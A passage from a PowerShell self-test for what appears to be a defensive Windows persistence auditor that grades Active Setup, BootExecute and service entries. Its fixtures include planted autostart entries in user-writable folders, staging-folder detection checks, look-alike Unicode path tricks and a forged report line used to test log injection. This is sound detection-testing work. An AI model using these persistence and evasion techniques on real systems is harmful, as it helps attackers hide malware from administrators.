    $tree = @{ 'c:\a' = 0x10; 'c:\a\b' = 0x10; 'c:\a\b\f.exe' = 0x20; 'c:\a\link' = 0x410; 'c:\a\cloud' = 0x410; 'c:\a\wof.exe' = 0x420; 'c:\a\file.txt' = 0x20; 'c:\a\nolist' = 0x10; 'c:\a\sp' = 0x10 }
    $tags = @{ 'c:\a\link' = [uint32]2684354563; 'c:\a\wof.exe' = [uint32]2147483671 }
    $lists = @{ 'c:\a\' = @('b', 'link', 'cloud', 'wof.exe', 'file.txt', 'denied', 'nolist', 'sp', 'gone.exe ', 'dots..', 'dotz', ([string][char]0xC9 + 't ')); 'c:\a\sp\' = @('x') }
    $attr = { param([string]$p) [void]$script:calls.Add('attr ' + $p); $k = Get-AsciiFold $p
        if ($k -ceq 'c:\a\denied') { return @{ Ok = $false; Denied = $true; Why = 'Access is denied.' } }
        if ($k -ceq 'c:\a\notready') { return @{ Ok = $false; Why = 'The device is not ready.' } }
        if ($tree.ContainsKey($k)) { return @{ Ok = $true; Value = $tree[$k] } }
        return @{ Missing = $true } }
    $tag = { param([string]$p) [void]$script:calls.Add('tag ' + $p); $k = Get-AsciiFold $p; if ($tags.ContainsKey($k)) { return $tags[$k] }; return $null }
    $list = { param([string]$p) [void]$script:calls.Add('list ' + $p); $k = Get-AsciiFold $p
        if ($k -ceq 'c:\a\nolist\') { return @{ Ok = $false; Denied = $true; Why = 'Access is denied.' } }
        if ($lists.ContainsKey($k)) { return @{ Ok = $true; Names = $lists[$k] } }
        return @{ Missing = $true } }
    function WalkCase { param([string]$P) $script:calls.Clear(); return (Get-PathWalk $P $attr $tag $list) }
    $w = WalkCase 'C:\a\b\f.exe'
    T 'walk: an ordinary file is cleared to be opened, after every folder on the way was looked at' ($w.State -eq 'go' -and ($script:calls -join '|') -ceq 'attr C:\a|attr C:\a\b|attr C:\a\b\f.exe') ($script:calls -join '|')
    $w = WalkCase 'C:\a\link\x\y.exe'
    T 'walk: a link on the way is not followed -- nothing below it is touched' ($w.State -eq 'reparse' -and (Test-Same ([string]$w.Link) 'C:\a\link') -and @($script:calls | Where-Object { $_ -cmatch 'link\\' }).Count -eq 0) ($script:calls -join '|')
    $w = WalkCase 'C:\a\cloud\y.exe'
    T 'walk: a reparse point whose tag could not be read counts as a link (a cloud placeholder would be fetched)' ($w.State -eq 'reparse') ([string]$w.State)
    $w = WalkCase 'C:\a\wof.exe'
    T 'walk: a file Windows itself keeps compressed (WOF tag) is an ordinary file' ($w.State -eq 'go') ([string]$w.State)
    $w = WalkCase 'C:\a\denied\y.exe'
    T 'walk: a folder whose attributes could not be read is UNREAD, and nothing below it is touched (a failed read is not the end of the walk)' ($w.State -eq 'unread' -and @($script:calls | Where-Object { $_ -cmatch 'denied\\' }).Count -eq 0) (([string]$w.State) + ' | ' + ($script:calls -join '|'))
    $w2 = WalkCase 'C:\a\notready\y.exe'
    T 'walk: "access denied" is told apart from every other failure (a standard-user token can explain only the first)' ($w.Denied -eq $true -and $w2.State -eq 'unread' -and $w2.Denied -eq $false) ("denied: $($w.Denied) | not ready: $($w2.State) $($w2.Denied)")
    $w = WalkCase 'C:\a\nothere\y.exe'
    T 'walk: a folder on the way that is not there makes the path absent' ($w.State -eq 'absent') ([string]$w.State)
    $w = WalkCase 'C:\a\b\nothere.exe'
    T 'walk: the file itself not being there is left to the caller, who asks its folder' ($w.State -eq 'go') ([string]$w.State)
    $w = WalkCase 'C:\a\file.txt\y.exe'
    T 'walk: a file where a folder is needed makes the path absent' ($w.State -eq 'absent') ([string]$w.State)
    $w = WalkCase 'C:\a\link\gone.exe \x.exe'
    T 'walk: a folder name ending in a space UNDER A LINK is never listed -- the link is met first' ($w.State -eq 'reparse' -and @($script:calls | Where-Object { $_ -cmatch '^list ' }).Count -eq 0) ($script:calls -join '|')
    $w = WalkCase 'C:\a\gone.exe \x.exe'
    T 'walk: a folder name ending in a space that its parent LISTS is unread (never opened), found by exact name' ($w.State -eq 'unread' -and ($script:calls -join '|') -ceq 'attr C:\a|list C:\a\') (([string]$w.State) + ' | ' + ($script:calls -join '|'))
    $w = WalkCase 'C:\a\other.exe \x.exe'
    T 'walk: a folder name ending in a space that its parent does NOT list is absent' ($w.State -eq 'absent') ([string]$w.State)
    $w = WalkCase 'C:\a\dots..\x.exe'
    T 'walk: a folder name ending in periods that the parent holds is unread' ($w.State -eq 'unread') ([string]$w.State)
    $w = WalkCase 'C:\a\dotz..\x.exe'
    T 'walk: a folder name ending in periods is unread when the parent holds the name WITHOUT them (Windows may read it either way)' ($w.State -eq 'unread') ([string]$w.State)
    $w = WalkCase 'C:\a\GONE.EXE \x.exe'
    T 'walk: the name is looked for the way the disk compares names -- without case' ($w.State -eq 'unread') ([string]$w.State)
    $w = WalkCase ('C:\a\' + [char]0xE9 + 't \x.exe')
    T 'walk: ... for every letter, not only A-Z (the cautious answer is "it is there")' ($w.State -eq 'unread') ([string]$w.State)
    $w = WalkCase 'C:\a\nolist\sp \x.exe'
    T 'walk: when the folder that would hold it cannot be listed, the answer is unread, never absent (and a refusal is said as one)' ($w.State -eq 'unread' -and $w.Denied -eq $true) (([string]$w.State) + ' ' + [string]$w.Denied)

    # ---- pieces ----
    $np = @(
        @('C:\Users\.\Public\x.exe', 'C:\Users\Public\x.exe'), @('C:\Users\\Public\x.exe', 'C:\Users\Public\x.exe'), @('C:/Users/Public/x.exe', 'C:\Users\Public\x.exe'),
        @('C:\Users\x\..\Public\x.exe', 'C:\Users\Public\x.exe'), @('C:\..\..\x.exe', 'C:\x.exe'), @('C:\Windows\Tasks.\x.exe', 'C:\Windows\Tasks\x.exe'),
        @('C:\a\x.exe. .', 'C:\a\x.exe'), @('C:\a \x.exe', 'C:\a \x.exe'), @('C:\a\...\x.exe', 'C:\a\...\x.exe'), @('\\h\s\x', '\\h\s\x'),
        @(('C:\Windows\' + $SHY + '\System32\x.exe'), ('C:\Windows\' + $SHY + '\System32\x.exe')), @(('C:\a\.' + $ZW + '\x.exe'), ('C:\a\.' + $ZW + '\x.exe')))
    foreach ($q in $np) { T "Windows reads '$(Show $q[0])' as '$(Show $q[1])'" (Test-Same (Get-NormalWinPath $q[0]) $q[1]) (Show (Get-NormalWinPath $q[0])) }
    T 'a staging folder is found under another spelling, with or without a drive letter; a folder that only begins like one is not one' ((Test-StagingText 'C:\Users\.\Public\x.exe /s') -and (Test-StagingText 'xcopy C:\src C:\Users\Public') -and (Test-StagingText '"C:\Users\Public"') -and (Test-StagingText '/load \Users\.\Public\x') -and (Test-StagingText '..\..\Users\Public\x') -and (Test-StagingText 'C:\USERS\PUBLIC\x') -and
        -not (Test-StagingText 'C:\Users\Public Documents\x.exe') -and -not (Test-StagingText 'C:\Temp Files\x.exe /s') -and -not (Test-StagingText '"C:\Program Files\Vendor\Downloads Manager\dm.exe" /s') -and -not (Test-StagingText 'C:\Users\v\AppData\Local\Temp\..\x.exe') -and
        -not (Test-StagingText ('C:\Users\Publ' + [char]0x0131 + 'c\x.exe')) -and -not (Test-StagingText '/l*v C:\Users\Public\a.log' 'C:\Users\Public\a.log')) ''
    T 'a forward slash is a separator in a CreateProcess try, and .exe is added only when the last name has no extension' ((Test-Same (Get-TryPath 'C:/Program Files/Acme.v2/evil') 'C:\Program Files\Acme.v2\evil.exe') -and (Test-Same (Get-TryPath 'C:\a\gone.exe /s') 'C:\a\gone.exe \s.exe') -and (Test-Same (Get-TryPath 'C:\a\tool.') 'C:\a\tool.') -and (Test-Same (Get-TryPath 'C:\a\x.dat') 'C:\a\x.dat')) (Get-TryPath 'C:\a\gone.exe /s')
    T 'a reading that ends in a backslash names a folder, not a program: it is not a try' (@(Get-CreateProcessTries 'C:\a\ b.exe').Count -eq 1 -and (Test-Same ([string]@(Get-CreateProcessTries 'C:\a\ b.exe')[0].Try) 'C:\a\ b.exe')) ((@(Get-CreateProcessTries 'C:\a\ b.exe') | ForEach-Object { $_.Try }) -join ' | ')
    T 'CreateProcess splits on a space or a tab only: a no-break space, or a soft hyphen after a backslash, is part of the name' ((@(Get-CreateProcessTries ('C:\a\app' + $NBSP)).Count -eq 1) -and (Test-Same ([string]@(Get-CreateProcessTries ('C:\a\app' + $NBSP))[0].Try) ('C:\a\app' + $NBSP + '.exe')) -and (@(Get-CreateProcessTries ('C:\a\' + $SHY + ' /x')).Count -eq 2)) ((@(Get-CreateProcessTries ('C:\a\' + $SHY + ' /x')) | ForEach-Object { Show $_.Try }) -join ' | ')
    T 'a folder name loses its trailing space in the second reading; the file name and the rest are kept' ((Test-Same (Get-SpaceTrimmedPath 'C:\a \b  \c d.exe') 'C:\a\b\c d.exe') -and (Test-Same (Get-SpaceTrimmedPath 'C:\a\b.exe') 'C:\a\b.exe') -and (Test-Same (Get-SpaceTrimmedPath 'C:\a\ \b.exe') 'C:\a\b.exe')) (Get-SpaceTrimmedPath 'C:\a \b  \c d.exe')
    T 'a name no file can have is told from one that may exist but may not be opened' ((Test-ImpossibleName 'C:\a\gone.exe C:\b\c.xml') -and (Test-ImpossibleName 'C:\a\gone.exe "x') -and (Test-ImpossibleName ('C:\' + ('a' * 260))) -and -not (Test-ImpossibleName 'C:\a\gone.exe a:b.exe') -and -not (Test-ImpossibleName 'C:\a\NUL.exe')) ''
    $d = Get-DllSpec '"C:\Program Files\Vendor\x y.dll",Entry'
    T 'a quoted DLL path with spaces is read whole' ($d.Ok -and (Test-Same $d.Dll 'C:\Program Files\Vendor\x y.dll') -and (Test-Same $d.Export 'Entry') -and $d.Tail.Length -eq 0) ($d.Dll + ' | ' + $d.Export)
    $d = Get-DllSpec 'shell32.dll,Control_RunDLL desk.cpl,,2'
    T 'what follows the entry point is kept apart as the text handed to it' ($d.Ok -and (Test-Same $d.Dll 'shell32.dll') -and (Test-Same $d.Export 'Control_RunDLL') -and (Test-Same $d.Tail 'desk.cpl,,2')) ($d.Dll + ' | ' + $d.Export + ' | ' + $d.Tail)
    T 'an unquoted DLL name ends at the first space, as rundll32 reads it: one with a space in it is not accounted for' (-not (Get-DllSpec 'C:\Program Files\Vendor\x.dll,Entry').Ok -and -not (Get-DllSpec 'shell32.dll Control_RunDLL').Ok -and -not (Get-DllSpec 'shell32.dll,#61').Ok -and -not (Get-DllSpec '').Ok) ''
    T 'plain switches and plain words are accounted for; a path, a number, an address and a quoted string are not' ((Get-UnaccountedArg ' /s /n /i:/UserInstall --channel=stable OCInstallUserConfigOE -UserConfig /FirstLogon').Length -eq 0 -and (Test-Same (Get-UnaccountedArg ' /s 3389') '3389') -and (Test-Same (Get-UnaccountedArg ' -x a.b') 'a.b') -and (Test-Same (Get-UnaccountedArg ' "x"') 'x') -and (Test-Same (Get-UnaccountedArg (' -User' + $K)) ('-User' + $K))) (Get-UnaccountedArg ' /s 3389')
    T 'the Windows folder is admin-only by name, its user-writable folders are not, and neither is ProgramData, another drive or a look-alike of Program Files' ((Test-AdminOnlyPath 'C:\Windows\System32\x.dll' $SR) -and (Test-AdminOnlyPath 'C:\WINDOWS\system32\x.dll' $SR) -and (Test-AdminOnlyPath 'C:\Program Files (x86)\V\x.exe' $SR) -and (Test-AdminOnlyPath 'C:\Program.exe' $SR) -and -not (Test-AdminOnlyPath 'C:\Windows\Tasks\x.exe' $SR) -and -not (Test-AdminOnlyPath 'C:\Windows\TRACING\x.exe' $SR) -and -not (Test-AdminOnlyPath 'C:\Windows\Tasks.\x.exe' $SR) -and -not (Test-AdminOnlyPath 'C:\ProgramData\x.exe' $SR) -and -not (Test-AdminOnlyPath 'D:\Program Files\V\x.exe' $SR) -and -not (Test-AdminOnlyPath 'C:\NewFolder\x.exe' $SR) -and
        -not (Test-AdminOnlyPath ('C:\Program F' + $DOTI + 'les\V\x.exe') $SR) -and -not (Test-AdminOnlyPath ('C:\W' + $DOTI + 'ndows\System32\x.dll') $SR) -and -not (Test-AdminOnlyPath ('C:\Program' + $SHY + ' Files\V\x.exe') $SR)) ''
    T 'only the whole name of a Microsoft signer counts; a name that begins with Microsoft does not' ((Test-MicrosoftSigner 'Microsoft Windows') -and (Test-MicrosoftSigner 'Microsoft Corporation') -and -not (Test-MicrosoftSigner 'Microsoft Windows Hardware Compatibility Publisher') -and -not (Test-MicrosoftSigner 'Microsoft Solutions LLC') -and -not (Test-MicrosoftSigner 'microsoft windows') -and -not (Test-MicrosoftSigner ('Microsoft Windows' + $ZW))) ''
    T "text is printed on one line, and a character outside plain ASCII by its number, so a look-alike letter cannot pass for the letter" ((Test-Same (Get-CleanText ("a`r`nb" + [char]0x202E + "c`td" + [char]0x2028 + 'e' + $K + $SHY)) 'a  b<U+202E>c d e<U+212A><U+00AD>')) (Get-CleanText ("a`r`nb" + [char]0x202E + 'c'))
    T 'exact comparisons: a soft hyphen, a zero-width space, KELVIN SIGN and dotted capital I are never equal to nothing, k or i' (-not (Test-Same ('ab' + $SHY) 'ab') -and -not (Test-InList ('U' + $ZW) @('U')) -and -not (Test-Same (Get-AsciiFold ('autoch' + $K)) 'autochk') -and -not (Test-Same (Get-AsciiFold ('W' + $DOTI + 'N')) 'win') -and (Test-Same (Get-AsciiFold 'WINDOWS') 'windows') -and -not (Test-Ends ('C:\a\' + $SHY) '\') -and -not (Test-Starts ($SHY + 'x') 'x') -and (Get-IndexOf ('a' + $SHY + 'b') 'ab') -lt 0) ''

    # ---- the report: gaps, and a planted entry beside a benign one ----
    function ReportCase { param([object[]]$Roots)
        return (Get-ActiveSetupReport -Roots $Roots -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot $SR -SystemDrive 'C:')
    }
    $mail = @{ Key = '{A}'; Name = 'Windows Mail'; Stub = '"C:\Program Files\Windows Mail\WinMail.exe" OCInstallUserConfigOE'; StubKind = 'String'; IsInstalled = '1' }
    $a = ReportCase @(
        @{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @('{BAD}'); Entries = @($mail, @{ Key = '{B}'; Name = ''; Stub = ''; StubKind = 'String'; IsInstalled = '1' }) },
        @{ Root = 'R2'; Required = $false; State = 'nokey' }); $t = $a.Lines -join "`n"
    T 'an unreadable component is a raised gap naming it; an optional root that is absent is not' ($a.Gap -eq 'WARNING' -and $a.Sev -eq 'OK' -and $t -cmatch '1 component\(s\) under R1 that could not be read: \{BAD\}' -and $t -cnotmatch 'R2' -and $t -cnotmatch 'none raised') $t
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'nokey' })
    T 'a missing native Installed Components key is a gap' ($a.Gap -eq 'WARNING' -and ($a.Lines -join ' ') -cmatch 'NOT performed') ($a.Lines -join ' | ')
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'unreadable'; Error = 'denied' })
    T 'an unreadable Installed Components key is a gap, never the all-clear' ($a.Gap -eq 'WARNING' -and ($a.Lines -join ' ') -cnotmatch '\[OK\]') ($a.Lines -join ' | ')
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @($mail, @{ Key = '{E}'; Name = "it's"; Stub = 'C:\Users\Public\update.exe'; StubKind = 'String'; IsInstalled = '1' }) })
    T 'a planted entry beside a benign one: CRITICAL, one hit, no all-clear, and an apostrophe in its name cannot end the label' ($a.Sev -eq 'CRITICAL' -and @($a.Hits).Count -eq 1 -and ($a.Lines -join ' ') -cnotmatch 'none raised' -and ($a.Lines -join "`n") -cmatch "(?m)^\[CRITICAL\] Active Setup '\{E\} \(its\)' ") ($a.Lines -join ' | ')
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @(
        $mail,
        @{ Key = '{V}'; Name = ''; Stub = '"C:\Program Files\Vendor\app.exe" /first'; StubKind = 'String'; IsInstalled = '1' },
        @{ Key = '{M}'; Name = ''; Stub = "msiexec.exe /fu $guid /qn"; StubKind = 'String'; IsInstalled = '1' },
        @{ Key = '{O}'; Name = ''; Stub = 'C:\Windows\system32\unregmp2.exe /ShowWMP'; StubKind = 'String'; IsInstalled = '0' }) })
    T 'the summary line says how many lines are known, how many are only listed and how many are switched off -- never "none suspicious" over lines that say "not cleared"' ($a.Sev -eq 'OK' -and $a.Gap -eq 'OK' -and ($a.Lines -join "`n") -cmatch '(?m)^\[OK\] Active Setup: 4 StubPath command\(s\) graded, none raised -- 1 known to Windows, Edge or Chrome, 2 listed and not cleared \(the \[INFO\] lines above\), 1 switched off\.\z') ($a.Lines[-1])
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @($mail, @{ Key = '{L}'; Name = ''; Stub = ('C:\W' + $DOTI + 'ndows\System32\ie4uinit.exe -UserConfig'); StubKind = 'String'; IsInstalled = '1' }) })
    T 'a report that prints a character by its number explains the notation once; one that prints none does not' (@($a.Lines | Where-Object { $_ -cmatch '^\[INFO\] A <U\+\.\.\.\.> in a line above is ONE character outside plain ASCII' }).Count -eq 1 -and @((ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @($mail) })).Lines | Where-Object { $_ -cmatch 'outside plain ASCII' }).Count -eq 0) ($a.Lines -join ' | ')
    $a = Get-ActiveSetupReport -Roots @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @($mail) }) -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot '' -SystemDrive ''
    T 'a fault inside the check on one entry is a WARNING on that entry, never a clean line and never no line' ($a.Sev -eq 'WARNING' -and @($a.Lines).Count -eq 1 -and $a.Lines[0] -cmatch "^\[WARNING\] Active Setup '\{A\} \(Windows Mail\)' StubPath could not be graded -- this check failed on it \(") ($a.Lines -join ' | ')
    # A fault that is the same on every PowerShell: a limit that is not a
    # number makes the comparison with it throw inside the grader.
    $savedMax = $script:MaxBootEntries
    try { $script:MaxBootEntries = 'not a number'; $b = BootCase @{ BootExecute = @{ State = 'present'; Value = @('autocheck autochk *', 'autocheck evilnat'); Kind = 'MultiString' } } }
    finally { $script:MaxBootEntries = $savedMax }
    T 'a fault inside the check on one boot value is a WARNING on that value, and no all-clear is said' ($b.Sev -eq 'WARNING' -and ($b.Lines -join "`n") -cmatch '(?m)^\[WARNING\] BootExecute entry list could not be graded -- this check failed on it \(' -and ($b.Lines -join ' ') -cnotmatch 'hold only') ($b.Lines -join ' | ')
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @() })
    T 'no StubPath at all is said as such, never "[OK] ... 0 graded"' ($a.Sev -eq 'OK' -and @($a.Lines).Count -eq 1 -and $a.Lines[0] -cmatch '^\[INFO\] Active Setup: no StubPath command was found') ($a.Lines -join ' | ')
    $forged = "{F}`r`n[OK] Active Setup: 9 StubPath command(s) graded, none raised."
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @(@{ Key = $forged; Name = "n`nm"; Stub = "C:\ProgramData\Acme\evil.exe`n[OK] x"; StubKind = 'String'; IsInstalled = '1' }) })
    T 'a component key, name or StubPath holding a line break cannot write a report line of its own' (@($a.Lines | Where-Object { $_ -cmatch "[`r`n]" }).Count -eq 0 -and @($a.Lines | Where-Object { $_ -cmatch '^\[OK\]' }).Count -eq 0 -and $a.Sev -eq 'WARNING') ($a.Lines -join ' | ')
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @(@{ Key = '{K}'; Name = ''; Stub = ''; StubKind = 'Binary'; IsInstalled = '1' }) })
    T 'a StubPath that is not text is graded (a WARNING), never skipped as empty' ($a.Sev -eq 'WARNING' -and ($a.Lines -join ' ') -cmatch 'StubPath is not text') ($a.Lines -join ' | ')
    $lots = @(); foreach ($i in 1..520) { $lots += @{ Key = "{N$i}"; Name = ''; Stub = 'C:\Windows\System32\ie4uinit.exe -UserConfig'; StubKind = 'String'; IsInstalled = '1' } }
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); More = 30; Entries = $lots })
    $gradedLines = @($a.Lines | Where-Object { $_ -cmatch "^\[OK\] Active Setup '\{N\d+\}'" }).Count
    T 'more components than any Windows holds: exactly 512 are graded and the rest -- graded or not even opened -- is a raised gap, never an all-clear' ($gradedLines -eq 512 -and $a.Gap -eq 'WARNING' -and ($a.Lines -join ' ') -cmatch 'NOT performed for 38 component\(s\) under R1: only the first 512 StubPath commands were graded' -and ($a.Lines -join ' ') -cnotmatch 'none raised') ("graded lines: $gradedLines | " + (($a.Lines | Select-Object -Last 1) -join ' | '))

    # ---- the pure functions, proved from this file's own syntax tree ----
    # Reading is not a proof. A function that judges text from the registry
    # may use ONLY what is listed here: these commands, these types, these
    # methods, these operators. Anything else fails. It is a list of what is
    # allowed, never of what is forbidden: the third version listed the
    # commands that touch a file, and a review walked past that list 19 ways
    # (an alias, a command name built from two strings, a type reached
    # through a variable, a method called through .Invoke).
    $tk = $null; $perr = $null
    $ast = [System.Management.Automation.Language.Parser]::ParseFile($PSCommandPath, [ref]$tk, [ref]$perr)
    $L = 'System.Management.Automation.Language.'
    $pure = @('Split-AtNul', 'Get-NulCutGrade', 'Get-EnvNulLine', 'Get-AsciiFold', 'Test-Same', 'Test-InList', 'Test-Starts', 'Test-Ends', 'Get-IndexOf', 'Get-LastIndexOf', 'Test-SameName', 'Test-StartsName', 'Get-KnownArgs',
              'Get-CreateProcessTries', 'Join-WinPath', 'Get-WinLeaf', 'Get-CleanText', 'Get-NormalWinPath', 'Test-PlainName', 'Test-OpenablePath', 'Test-ImpossibleName', 'Get-MaxSev',
              'Get-OneLine', 'Get-FileFacts', 'Test-Present', 'Find-OnSearchPath', 'Get-PathWalk', 'Test-InSystemDir', 'Test-AdminOnlyPath', 'Test-StagingText', 'Get-FirstToken',
              'Test-MicrosoftSigner', 'Get-BuiltName', 'Get-CodePointNote', 'Test-AutochkEntry', 'Get-NativeImagePath', 'Get-BootEntryVerdict', 'Get-BootReport', 'Expand-StubText', 'Get-TryPath',
              'Get-SpaceTrimmedPath', 'Resolve-StubProgram', 'Get-ProgramClass', 'Get-ArgTokens', 'Get-UnaccountedArg', 'Get-UnaccountedVendorArg', 'Get-DllSpec', 'Get-StockArgAccount', 'Get-HandedFacts',
              'Get-PerUserRoots', 'Test-PerUserText', 'Get-StubGrade', 'Get-StubVerdict', 'Get-ActiveSetupReport', 'Get-TokenElevated', 'Test-OwnAppData', 'Get-RunReport', 'Get-NonPlainSwitch', 'Get-StartupReport', 'Get-PercentDecoded',
              'Test-KnownRowPath', 'Get-SvchostGroup', 'Get-ServiceDllGrade', 'Get-ServiceReport', 'Expand-WithTable', 'Get-VarShown', 'Test-SameExpanded', 'Test-SameDll', 'Test-AdminFolder', 'Get-FailureCommandGrade', 'Test-ChainStatusOk', 'Test-PinnedEnd', 'Get-StatusText')
    # The doors: functions that touch the registry or the disk. They are
    # handed only what a pure function passed on.
    $live = @('Read-RegValueState', 'Get-RegKeyLastWrite', 'Get-PathLocality', 'Test-LocalFilePath', 'Get-WhenLine', 'Write-WhenCaveat', 'Write-Marker', 'Get-OpenPath', 'Get-LogicalPath', 'Get-LongPath',
              'Get-ReparseTag', 'Get-DriveKind', 'Read-ImageFacts', 'Get-ImageFacts', 'Read-ActiveSetupRoot', 'Get-SearchDirs', 'Get-KeyWhen', 'Read-RunValues',
              'Read-ShortcutLink', 'Read-UrlFile', 'Read-StartupItems', 'Read-ShellFolderValue', 'Invoke-NativeStartupPart',
              'Read-ServiceValue', 'Read-ServiceFailureActions', 'Read-ServiceEntries', 'Read-SvchostGroups', 'Get-MsixKind', 'Get-ServiceImageFacts', 'Open-ServiceKey', 'Read-MachineEnvironment', 'Test-BlockMapFile', 'Test-PackageChain', 'Get-PinnedRoots', 'Get-ImprintHasher')
    $okCommands = @('New-Object', 'Where-Object', 'ForEach-Object', 'Select-Object')
    $okNew = @('System.Collections.ArrayList', 'System.Collections.Generic.List[string]', 'System.Collections.Generic.List[object]')
    $okTypes = @('string', 'string[]', 'int', 'bool', 'char', 'uint32', 'regex', 'Math', 'Array', 'StringComparison', 'StringComparer', 'Environment', 'hashtable', 'scriptblock', 'object[]', 'void')
    $okTopTypes = $okTypes + @('CmdletBinding', 'switch', 'ValidateSet', 'System.Text.RegularExpressions.MatchEvaluator')
    $okMethods = @('Add', 'ToArray', 'RemoveAt', 'Contains', 'Substring', 'Replace', 'Trim', 'TrimEnd', 'TrimStart', 'Match', 'Matches', 'Min', 'Max', 'Sort',
                   'StartsWith', 'EndsWith', 'Equals', 'IndexOf', 'LastIndexOf', 'ExpandEnvironmentVariables', 'GetEnvironmentVariable', 'ToLowerInvariant')
    # A method that compares the way a dictionary does unless told otherwise
    # may be called only inside the function that tells it.
    $methodHome = @{ StartsWith = @('Test-Starts', 'Test-StartsName'); EndsWith = @('Test-Ends'); Equals = @('Test-Same', 'Test-InList', 'Test-SameName')
                     IndexOf = @('Get-IndexOf'); LastIndexOf = @('Get-LastIndexOf'); ToLowerInvariant = @('(lists)')
                     ExpandEnvironmentVariables = @('Expand-StubText'); GetEnvironmentVariable = @('Get-PerUserRoots') }
    $okStatic = @{ Ordinal = $pure; OrdinalIgnoreCase = @('Test-SameName', 'Test-StartsName') }
    # The only things a pure function may call through a variable.
    $injected = @{ 'Get-FileFacts' = @('Probe'); 'Test-OpenablePath' = @('DriveKind'); 'Find-OnSearchPath' = @('Which'); 'Get-PathWalk' = @('Attr', 'Tag', 'List'); 'Get-TokenElevated' = @('IsAdmin') }
    $okBinary = @('And', 'Or', 'Plus', 'Minus', 'Multiply', 'Divide', 'Rem', 'Format', 'Join', 'Is', 'IsNot', 'Band', 'Bor',
                  'Cmatch', 'Cnotmatch', 'Creplace', 'Csplit', 'Ieq', 'Ine', 'Ceq', 'Cne', 'Igt', 'Ige', 'Ilt', 'Ile')
    $okUnary = @('Not', 'Exclaim', 'Minus', 'PlusPlus', 'MinusMinus', 'PostfixPlusPlus', 'PostfixMinusMinus')
    # Words a pure function may compare with -eq: its own state words, never
    # text from the registry (that goes through Test-Same).
    $stateWords = @('OK', 'WARNING', 'CRITICAL', 'signed', 'unsigned', 'unverified', 'absent', 'dir', 'notlocal', 'reparse', 'unread', 'go', 'found', 'notfound', 'relative', 'none',
                    'nokey', 'unreadable', 'unplaced', 'scripthost', 'interpreter', 'vendor', 'ms-other', 'stock-inert', 'stock-rundll', 'stock-regsvr', 'stock-msi')
    $badVars = @('ExecutionContext', 'PSCmdlet', 'Host', 'MyInvocation', 'PSScriptRoot', 'PSCommandPath', 'PWD', 'HOME', 'Error', 'input', 'args', 'this', 'PSBoundParameters', 'PROFILE', 'PSHOME', 'ShellId')

    $selfIf = @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses[0].Item1.Extent.Text -ceq '$SelfTest' }, $false))
    $selfStart = -1; $selfEnd = -1
    if ($selfIf.Count -eq 1) { $selfStart = $selfIf[0].Extent.StartOffset; $selfEnd = $selfIf[0].Extent.EndOffset }
    # Where a node sits: inside the self-test, inside one of the tool's own
    # functions (the outermost one), or in the lists above the self-test or
    # the live half below it. By position, from the functions' own extents.
    $fnSpans = @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true) |
        Where-Object { $_.Extent.StartOffset -lt $selfStart -or $_.Extent.StartOffset -ge $selfEnd } | Sort-Object { $_.Extent.StartOffset })
    $spanStart = New-Object System.Collections.Generic.List[int]; $spanEnd = New-Object System.Collections.Generic.List[int]; $spanName = New-Object System.Collections.Generic.List[string]
    foreach ($fd in $fnSpans) {
        # A function inside another counts as the outer one.
        if ($spanEnd.Count -gt 0 -and $fd.Extent.StartOffset -lt $spanEnd[$spanEnd.Count - 1]) { continue }
        $spanStart.Add($fd.Extent.StartOffset); $spanEnd.Add($fd.Extent.EndOffset); $spanName.Add([string]$fd.Name)
    }
    function ZoneOf { param($Node)
        $o = $Node.Extent.StartOffset
        if ($o -ge $selfStart -and $o -lt $selfEnd) { return '(selftest)' }
        $i = $spanStart.BinarySearch($o)
        if ($i -lt 0) { $i = (-bnot $i) - 1 }
        if ($i -ge 0 -and $o -lt $spanEnd[$i]) { return $spanName[$i] }
        if ($o -lt $selfStart) { return '(lists)' }
        return '(main)'
    }
    function Checked { param([string]$Zone) return ($Zone -ceq '(lists)' -or $pure -ccontains $Zone) }
    # A regex pattern: no option group (a pattern that ignores case does it
    # by language rules) and, outside the two lists that only ever raise, no
    # class that means "any letter, digit or space of any script".
    function PatternFault { param([string]$Pattern, [bool]$AllowClasses)
        if ($Pattern -cmatch '\(\?[imnsx-]+[:)]') { return 'an option group' }
        if ($AllowClasses) { return '' }
        for ($i = 0; $i -lt $Pattern.Length - 1; $i++) {
            if ($Pattern[$i] -ceq [char]92) { if ('wWdDsSbB'.Contains([string]$Pattern[$i + 1])) { return ('\' + $Pattern[$i + 1]) }; $i++ }
        }
        return ''
    }
    function Unwrap { param($Node)
        $n = $Node
        while ($n -is [System.Management.Automation.Language.ParenExpressionAst] -and $n.Pipeline -is [System.Management.Automation.Language.PipelineAst] -and
               $n.Pipeline.PipelineElements.Count -eq 1 -and $n.Pipeline.PipelineElements[0] -is [System.Management.Automation.Language.CommandExpressionAst]) {
            $n = $n.Pipeline.PipelineElements[0].Expression
        }
        return $n
    }
    # Is this side of a comparison a number (or, for -eq, a constant that is
    # safe to compare with one)?
    function NumberLike { param($Node)
        $n = Unwrap $Node
        if ($n -is [System.Management.Automation.Language.ConstantExpressionAst] -and -not ($n -is [System.Management.Automation.Language.StringConstantExpressionAst])) { return $true }
        if ($n -is [System.Management.Automation.Language.MemberExpressionAst] -and -not ($n -is [System.Management.Automation.Language.InvokeMemberExpressionAst]) -and
            $n.Member -is [System.Management.Automation.Language.StringConstantExpressionAst] -and @('Length', 'Count', 'Index') -ccontains $n.Member.Value) { return $true }
